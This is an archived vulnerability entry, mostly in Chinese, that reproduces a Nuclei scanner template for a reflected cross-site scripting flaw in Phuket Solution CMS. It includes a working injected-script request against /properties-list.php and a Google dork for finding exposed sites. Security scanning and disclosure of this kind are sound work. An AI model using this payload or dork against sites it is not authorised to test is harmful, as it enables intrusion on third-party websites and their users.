---
title: 'phuket-cms-xss: Phuket Solution CMS - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Phuket Solution CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phuket-cms-xss.yaml
biupoc_url: https://poc.biu.life/ti/cdAa-gBHPiIWvc6dXBJL72H6p2DeMeU98nWXMal9pgm1jXv-Ai11ysKpNONhAMyAaVVvsn0Gqiao89hAIeDK06vcJ6haIJL1R2iuAbRc
references:
- https://s4e.io/tools/phuket-solution-cms-cross-site-scripting
- https://s4e.io/tools/phuket-solution-cms-sql-injection
- https://www.scribd.com/document/750003702/nykaa
- https://www.exploitalert.com/view-details.html?id=36234
---

# phuket-cms-xss: Phuket Solution CMS - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cdAa-gBHPiIWvc6dXBJL72H6p2DeMeU98nWXMal9pgm1jXv-Ai11ysKpNONhAMyAaVVvsn0Gqiao89hAIeDK06vcJ6haIJL1R2iuAbRc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Phuket Solution CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Phuket Solutions CMS is vulnerable to Reflected XSS in which an attacker injects malicious executable scripts into the code of a trusted application or website.

## PoC

```yaml
id: phuket-cms-xss

info:
  name: Phuket Solution CMS - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Phuket Solutions CMS is vulnerable to Reflected XSS in which an attacker injects malicious executable scripts into the code of a trusted application or website.
  reference:
    - https://www.exploitalert.com/view-details.html?id=36234
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
    google-query: intext:"Developed by Phuket Solution"
  tags: xss,phuket,phuket-cms,vuln

http:
  - raw:
      - |
        GET /properties-list.php?property-types=1&types=2&location=&prices=&bedroom=&code=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "<script>alert(document.domain)</script>") && contains(body, "Phuket Solution")'
        condition: and
# digest: 4b0a00483046022100be4f770637b89fe160e873ba7282503eb6c10887bf28f1f325f0e504a40496ea022100e3a3a7ae8210d903cef2fb55a494d0f935d6e8b74d071e72ff8ae9a8f180b7b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_phuket-cms-xss-phuket-solution-cms-cross-site-scripting.yaml`](../../pocs/2025/2025_phuket-cms-xss-phuket-solution-cms-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phuket-cms-xss.yaml
- https://s4e.io/tools/phuket-solution-cms-cross-site-scripting
- https://s4e.io/tools/phuket-solution-cms-sql-injection
- https://www.scribd.com/document/750003702/nykaa
- https://www.exploitalert.com/view-details.html?id=36234
